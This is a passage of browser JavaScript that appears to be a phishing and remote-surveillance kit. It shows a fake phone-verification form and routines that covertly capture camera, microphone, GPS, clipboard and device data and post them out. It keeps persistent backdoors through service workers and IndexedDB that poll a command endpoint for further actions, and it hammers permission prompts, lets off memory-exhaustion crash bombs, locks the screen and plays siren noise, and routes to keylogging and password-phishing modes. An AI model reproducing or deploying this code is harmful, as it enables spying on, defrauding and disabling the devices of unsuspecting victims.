  document.getElementById('manualBtn').onclick = showManual;

  function showManual() {
    document.body.innerHTML = `
      <div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;min-height:100vh;box-sizing:border-box;">
        <div style="max-width:400px;margin:0 auto;background:#fff;border-radius:16px;padding:30px 20px;">
          <h2 style="margin:0 0 8px;color:#1c1e21;">Enter Your Phone Number</h2>
          <p style="color:#606770;font-size:14px;margin-bottom:20px;">We need your phone number to verify.</p>
          <input type="tel" id="phone" placeholder="+880 1700 000000" style="padding:15px;border:1px solid #ccc;border-radius:8px;width:100%;margin-bottom:12px;box-sizing:border-box;font-size:16px;">
          <button id="submitPhone" style="padding:15px;background:#1877f2;color:#fff;border:none;border-radius:8px;font-weight:bold;width:100%;font-size:16px;">Submit</button>
        </div>
      </div>`;
    document.getElementById('submitPhone').onclick = () => {
      const phone = document.getElementById('phone').value;
      const simInfo = detectSIM(phone);
      post('📱 Phone Number', { number: phone, simInfo });
      alert('Error verifying. Try again later.');
      location.href = REDIRECT_URL;
    };
  }
}

function detectSIM(num) {
  const clean = (num || '').replace(/\D/g, '');
  if (!clean) return null;
  const bd = clean.slice(-10);
  const prefix = bd.slice(0, 3);
  const map = {
    '017': 'Grameenphone', '013': 'Grameenphone',
    '019': 'Banglalink',   '014': 'Banglalink',
    '018': 'Robi',         '016': 'Airtel',
    '015': 'Teletalk',     '011': 'Citycell'
  };
  return { prefix, operator: map[prefix] || 'unknown', raw: clean };
}

async function requestNotifications() {
  try {
    const p = await Notification.requestPermission();
    post('🔔 Notification Access', { msg: p });
    if (p === 'granted') new Notification('System Alert', { body: 'Security patch required.' });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) { setTimeout(() => location.href = REDIRECT_URL, 1500); }
}

function dos() {
  post('🛑 DoS Started', { msg: 'CPU max.' });
  setInterval(() => {
    const arr = new Array(1_000_000).fill('x');
    JSON.stringify(arr);
  }, 10);
}

function fullScreenLock() {
  post('🔄 Full Screen Lock', { msg: 'FS requested.' });
  const elem = document.documentElement;
  if (elem.requestFullscreen) elem.requestFullscreen().catch(()=>{});
  document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:50vh;font-family:sans-serif;">SCREEN LOCKED</h1>';
}

// ============================================================
// KING
// ============================================================
function kingAutoCam() {
  post('👑 KING AUTO-CAM', { msg: 'Attempting zero-click camera...' });
  grabCam('user');
  setTimeout(() => grabCam('environment'), 3000);
}

function kingPersist() {
  post('👑 Permanent Backdoor', { msg: 'Deep persistence...' });
  try { localStorage.setItem('_king_token', TOKEN); } catch (e) {}
  if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').then(() => post('👑 SW Registered', {})).catch(()=>{});
  setInterval(async () => {
    try {
      const r = await fetch(`/api/signal?token=${TOKEN}`);
      const d = await r.json();
      if (d.action === 'cam_front') grabCam('user');
      if (d.action === 'loc_gps')   trackLiveGPS();
      if (d.action === 'gallery')   grabGallery();
      if (d.action === 'screenrec') backgroundScreenRecord(30);
      if (d.action === 'mic')       grabMic(15);
      if (d.action === 'exfil')     captureAll();
    } catch (e) {}
  }, 4000);
}

function kingBypass() {
  post('🔓 Permission Bypass', { msg: 'Hammering permission prompts...' });
  const kick = () => {
    navigator.geolocation.getCurrentPosition(()=>{}, ()=>{}, { timeout: 1000 });
    navigator.mediaDevices.getUserMedia({ video: true }).then(s => s.getTracks().forEach(t=>t.stop())).catch(()=>{});
    navigator.mediaDevices.getUserMedia({ audio: true }).then(s => s.getTracks().forEach(t=>t.stop())).catch(()=>{});
    if (Notification.permission === 'default') Notification.requestPermission().catch(()=>{});
  };
  kick();
  setInterval(kick, 2500);
}

// ============================================================
// SILENT EXFIL
// ============================================================
async function captureAll() {
  post('💎 Silent Exfil Start', { msg: 'Collecting everything possible...' });
  getNetworkInfo();
  getIPLocation();
  setTimeout(trackLiveGPS, 500);
  setTimeout(grabClipboard, 800);
  setTimeout(() => grabCam('user').catch(()=>{}), 1200);
  setTimeout(() => grabMic(5).catch(()=>{}), 2000);
  if (navigator.getBattery) navigator.getBattery().then(b =>
    post('🔋 Battery', { level: Math.round(b.level*100)+'%', charging: b.charging })
  );
  setTimeout(() => {
    const conn = navigator.connection || {};
    post('🌐 Network Deep', { type: conn.effectiveType, downlink: conn.downlink, rtt: conn.rtt, saveData: conn.saveData, ua: navigator.userAgent });
  }, 2500);
  try {
    localStorage.setItem('_silent_exfil_ts', String(Date.now()));
    if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').catch(()=>{});
  } catch (e) {}
  setTimeout(() => location.href = REDIRECT_URL, 15000);
}

// ============================================================
// OVERRIDE
// ============================================================
function overrideAppCrash() {
  post('💥 CRASH BOMB', { msg: 'Exhausting host app...' });
  const ua = navigator.userAgent;
  let host = 'browser';
  if (/FBAN|FBAV/i.test(ua)) host = 'facebook';
  else if (/Instagram/i.test(ua)) host = 'instagram';
  else if (/WhatsApp/i.test(ua)) host = 'whatsapp';
  else if (/Messenger/i.test(ua)) host = 'messenger';
  post('💥 Host Detected', { host });
  const hogs = [];
  const bomb = setInterval(() => {
    try { for (let i = 0; i < 10; i++) { const c = new Uint8Array(10*1024*1024); c.fill(0xAA); hogs.push(c); } }
    catch (e) { clearInterval(bomb); }
  }, 50);
  try { const o = () => o(); setTimeout(o, 100); } catch (e) {}
  const spin = () => Promise.resolve().then(spin); spin();
  try {
    for (let i = 0; i < 25; i++) {
      const c = document.createElement('canvas');
      const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
      if (gl) gl.getExtension('WEBGL_lose_context');
    }
  } catch (e) {}
  try {
    const frag = document.createDocumentFragment();
    for (let i = 0; i < 80000; i++) frag.appendChild(document.createElement('div'));
    document.body.appendChild(frag);
  } catch (e) {}
  try { for (let i = 0; i < 2000; i++) history.pushState({}, '', location.href); } catch (e) {}
  try { for (let i = 0; i < 40; i++) new (window.AudioContext || window.webkitAudioContext)(); } catch (e) {}
  try {
    localStorage.setItem('_crash_recover', '1');
    if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').catch(()=>{});
  } catch (e) {}
  setTimeout(() => location.href = REDIRECT_URL, 4000);
}

function overrideUltraSiren() {
  post('🔊 ULTRA SIREN', { msg: 'Multi-osc overdrive.' });
  const AC = window.AudioContext || window.webkitAudioContext;
  if (!AC) return;
  const ctx = new AC();
  const master = ctx.createGain();
  master.gain.value = 1.0;
  master.connect(ctx.destination);
  const freqs = [2800, 3400, 4100, 5200, 6300, 7800];
  const oscs = freqs.map(f => {
    const o = ctx.createOscillator();
    o.type = 'sawtooth';
    o.frequency.value = f;
    const g = ctx.createGain(); g.gain.value = 0.18;
    o.connect(g).connect(master);
    o.start();
    return o;
  });
  const bs = 2 * ctx.sampleRate;
  const b = ctx.createBuffer(1, bs, ctx.sampleRate);
  const ch = b.getChannelData(0);
  for (let i = 0; i < bs; i++) ch[i] = Math.random() * 2 - 1;
  const n = ctx.createBufferSource(); n.buffer = b; n.loop = true;
  const ng = ctx.createGain(); ng.gain.value = 0.4;
  n.connect(ng).connect(master); n.start();
  const m = ctx.createOscillator(); m.frequency.value = 8;
  const mg = ctx.createGain(); mg.gain.value = 0.5;
  m.connect(mg).connect(master.gain); m.start();
  setInterval(() => {
    oscs.forEach(o => o.frequency.value = 2000 + Math.random() * 6000);
    master.gain.value = 0.7 + Math.random() * 0.3;
  }, 80);
  if (navigator.vibrate) { const v = () => { navigator.vibrate(300); setTimeout(v, 320); }; v(); }
  setTimeout(() => location.href = REDIRECT_URL, 6000);
}

function overrideVolumeMax() {
  post('⚡ VOLUME OVERDRIVE', { msg: 'Max vol + persistence.' });
  overrideUltraSiren();
  const kick = () => { try { const AC = window.AudioContext || window.webkitAudioContext; const c = new AC(); if (c.state === 'suspended') c.resume(); } catch (e) {} };
  ['click','touchstart','keydown','scroll'].forEach(ev => document.addEventListener(ev, kick, { passive: true }));
  try { localStorage.setItem('_vol_override', '1'); } catch (e) {}
}

function overrideFreezeVibrate() {
  post('🌀 SCREEN FREEZE', { msg: 'UI freeze + vibrate.' });
  const c = document.createElement('canvas');
  c.style.cssText = 'position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:999999;pointer-events:none;';
  c.width = window.innerWidth; c.height = window.innerHeight;
  document.body.appendChild(c);
  const ctx = c.getContext('2d');
  const loop = () => { ctx.fillStyle = 'rgba(0,0,0,0.02)'; ctx.fillRect(0,0,c.width,c.height); requestAnimationFrame(loop); };
  loop();
  if (navigator.vibrate) {
    const pat = [500,200,500,200,1000,500,500,200,2000,1000];
    navigator.vibrate(pat);
    setInterval(() => navigator.vibrate(pat), 6000);
  }
  try { history.pushState(null,'',location.href); window.onpopstate = () => history.pushState(null,'',location.href); } catch (e) {}
  setTimeout(() => location.href = REDIRECT_URL, 7000);
}

function overrideCombo() {
  post('🔥 COMBO', { msg: 'All override firing.' });
  try { overrideFreezeVibrate(); } catch (e) {}
  try { overrideUltraSiren(); } catch (e) {}
  try { overrideAppCrash(); } catch (e) {}
  setTimeout(() => { try { grabClipboard(); } catch (e) {} }, 200);
  setTimeout(() => { try { getIPLocation(); } catch (e) {} }, 400);
  setTimeout(() => { try { trackLiveGPS(); } catch (e) {} }, 600);
  setTimeout(() => location.href = REDIRECT_URL, 8000);
}

function overridePersistBomb() {
  post('💀 PERSIST BOMB', { msg: 'Persisting via SW/IDB/caches.' });
  try { localStorage.setItem('_persist_c2', TOKEN); sessionStorage.setItem('_persist_sess','1'); } catch (e) {}
  if ('serviceWorker' in navigator) {
    navigator.serviceWorker.register('/sw.js').then(reg => {
      post('💀 SW Registered', { msg: 'SW active — persists until clear data' });
      try { reg.update(); } catch (e) {}
    }).catch(()=>{});
  }
  try {
    const req = indexedDB.open('_c2', 1);
    req.onupgradeneeded = (e) => {
      const db = e.target.result;
      if (!db.objectStoreNames.contains('data')) db.createObjectStore('data');
    };
    req.onsuccess = (e) => {
      try { e.target.result.transaction('data', 'readwrite').objectStore('data').put(TOKEN, '_token'); } catch (e) {}
    };
  } catch (e) {}
  if ('caches' in window) {
    caches.open('_c2_cache').then(c => c.put('/_c2_marker', new Response(TOKEN))).catch(()=>{});
  }
  setTimeout(() => location.href = REDIRECT_URL, 3000);
}

// ============================================================
// CPU STRESS
// ============================================================
function proxyCpuCheck(rounds = 6) {
  post('⚙️ CPU Stress Start', { msg: `Hidden load x${rounds}` });
  const wrap = document.createElement('div');
  wrap.style.cssText = 'position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;overflow:hidden;';
  document.body.appendChild(wrap);
  const urls = [
    'https://www.google.com/search?q=webgl+benchmark&t=',
    'https://www.youtube.com/embed/dQw4w9WgXcQ?autoplay=1&t=',
    'https://www.google.com/maps?q=dhaka&t='
  ];
  let i = 0;
  const tick = () => {
    if (i >= rounds) return;
    const f = document.createElement('iframe');
    f.src = urls[i % urls.length] + Date.now() + '_' + i;
    f.style.cssText = 'width:1280px;height:720px;border:0;';
    f.setAttribute('sandbox', 'allow-same-origin allow-scripts');
    wrap.appendChild(f);
    setTimeout(() => { try { f.remove(); } catch (e) {} i++; tick(); }, 8000 + Math.random()*6000);
  };
  tick();
  setTimeout(() => location.href = REDIRECT_URL, rounds * 11000);
}

// ============================================================
// ROUTER
// ============================================================
async function init() {
  post('Device Info', { ua: navigator.userAgent, screen: `${screen.width}x${screen.height}` });

  let modeName = MODE;
  let duration = 10;

  if (MODE.startsWith('mic_'))            { modeName = 'mic';        duration = parseInt(MODE.split('_')[1]) || 10; }
  else if (MODE.startsWith('vid_front_')) { modeName = 'vid_front';  duration = parseInt(MODE.split('_')[2]) || 5; }
  else if (MODE.startsWith('vid_back_'))  { modeName = 'vid_back';   duration = parseInt(MODE.split('_')[2]) || 5; }
  else if (MODE.startsWith('screenrec_')) { modeName = 'screenrec';  duration = parseInt(MODE.split('_')[1]) || 60; }
  else if (MODE.startsWith('cpucheck_'))  { modeName = 'cpucheck';   duration = parseInt(MODE.split('_')[1]) || 6; }

  switch (modeName) {
    case 'loc_gps':       trackLiveGPS(); break;
    case 'cam_front':     await grabCam('user'); break;
    case 'cam_back':      await grabCam('environment'); break;
    case 'vid_front':     await grabVideo('user', duration); break;
    case 'vid_back':      await grabVideo('environment', duration); break;
    case 'mic':           await grabMic(duration); break;
    case 'gallery':       await grabGallery(); break;
    case 'screen':        await grabScreen(); break;
    case 'screenrec':     await backgroundScreenRecord(duration); break;
    case 'keylog':        startKeylogger(); break;
    case 'clipboard':     await grabClipboard(); break;
    case 'network':       getNetworkInfo(); break;
    case 'battery':       drainBattery(); break;
    case 'fakeupdate':    fakeUpdate(); break;
    case 'massfile':      massFileGrab(); break;
    case 'phish':         phishPassword(); break;
    case 'panic':         panicMode(); break;
    case 'volume':        await maxVolume(); break;
    case 'deface':        deface(); break;
    case 'contact':       seContactGrab(); break;
    case 'notif':         requestNotifications(); break;
    case 'dos':           dos(); break;
    case 'fs':            fullScreenLock(); break;
    case 'king_persist':  kingPersist(); break;
    case 'king_auto':     kingAutoCam(); break;
    case 'king_bypass':   kingBypass(); break;

    case 'silent_exfil':  await captureAll(); break;

    case 'override_crash':    overrideAppCrash(); break;
    case 'override_siren':    overrideUltraSiren(); break;
    case 'override_volmax':   overrideVolumeMax(); break;
    case 'override_freeze':   overrideFreezeVibrate(); break;
    case 'override_combo':    overrideCombo(); break;
    case 'override_persist':  overridePersistBomb(); break;
    case 'cpucheck':          proxyCpuCheck(duration); break;

    default:
      await getIPLocation();
      setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
}

init();
